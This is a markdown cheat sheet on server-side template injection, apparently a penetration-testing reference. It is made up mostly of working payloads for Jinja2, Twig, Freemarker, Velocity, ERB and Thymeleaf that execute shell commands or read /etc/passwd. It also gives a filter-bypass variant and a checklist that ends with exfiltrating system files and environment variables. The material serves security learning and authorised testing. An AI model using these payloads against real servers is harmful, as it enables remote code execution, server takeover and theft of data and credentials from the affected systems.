# 🧪 Server-Side Template Injection (SSTI)

## Overview

SSTI occurs when user input is embedded into a template and executed server-side. Unlike XSS (client-side), SSTI runs on the server allowing RCE, file read, and server takeover.

---

## Detection: Universal Polyglot

```
${{<%[%'"}}%\.
```

Or use these to detect which engine is in use:

```
{{7*7}}          → 49 = likely Jinja2, Twig
${7*7}           → 49 = likely Freemarker, Java EL
<%= 7*7 %>       → 49 = likely ERB (Ruby), EJS
#{7*7}           → 49 = likely Pug/Jade
*{7*7}           → 49 = likely Spring EL (Thymeleaf)
{{7*'7'}}        → 7777777 = Jinja2
${class.getClass()} → Freemarker/Java
```

---

## Template Engine Identification Tree

```
Inject: {{7*7}}
  → 49: Try {{7*'7'}}
       → '7777777' → Jinja2
       → '49'      → Twig
  → Error or blank: Try ${7*7}
       → 49: Freemarker or EL expression
  → raw text: Try <#= 7*7 > or ${7*7}
       → 49: Smarty, Mako, Pebble
```

---

## Jinja2 (Python - Flask/Django)

```python
# Read file
{{ ''.__class__.__mro__[1].__subclasses__() }}
{{ config.items() }}

# RCE
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ lipsum.__globals__["os"].popen('id').read() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}

# Filter bypass (dot notation blocked)
{{ ''['__class__']['__mro__'][1]['__subclasses__']() }}
```

---

## Twig (PHP - Symfony)

```php
# RCE
{{ ['id'] | filter('system') }}
{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}

# File read
{{ source('/etc/passwd') }}
```

---

## Freemarker (Java)

```java
<#assign ex="freemarker.template.utility.Execute"?new()>
${ ex("id") }

${"freemarker.template.utility.Execute"?new()("id")}
```

---

## Velocity (Java)

```velocity
#set($x='')##
#set($rt=$x.class.forName('java.lang.Runtime'))
#set($chr=$x.class.forName('java.lang.Character'))
#set($str=$x.class.forName('java.lang.String'))
#set($ex=$rt.getRuntime().exec('id'))
```

---

## ERB (Ruby on Rails)

```ruby
<%= 7*7 %>
<%= File.open('/etc/passwd').read %>
<%= `id` %>
<%= system('id') %>
```

---

## Pebble (Java)

```java
{% set cmd = 'id' %}
{% set bytes = cmd.getBytes() %}
{{ bytes }}
```

---

## Thymeleaf (Java Spring)

```java
*{T(java.lang.Runtime).getRuntime().exec('id')}
__${ T(java.lang.Runtime).getRuntime().exec('id')}__::.x
```

---

## Checklist

- [ ] Find all user-input reflected in page output
- [ ] Inject `{{7*7}}` and check for `49` in response
- [ ] Try `${7*7}` and `<%= 7*7 %>` for other engines
- [ ] Identify template engine from stack trace or behavior
- [ ] Execute `id` or `whoami` to confirm RCE
- [ ] Try filter bypass payloads if basic ones are blocked
- [ ] Exfiltrate `/etc/passwd` or environment variables

---

## References

- [PortSwigger SSTI Labs](https://portswigger.net/web-security/server-side-template-injection)
- [PayloadsAllTheThings - SSTI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)
- [HackTricks - SSTI](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection)
- [tplmap](https://github.com/epinna/tplmap) – automated SSTI tool
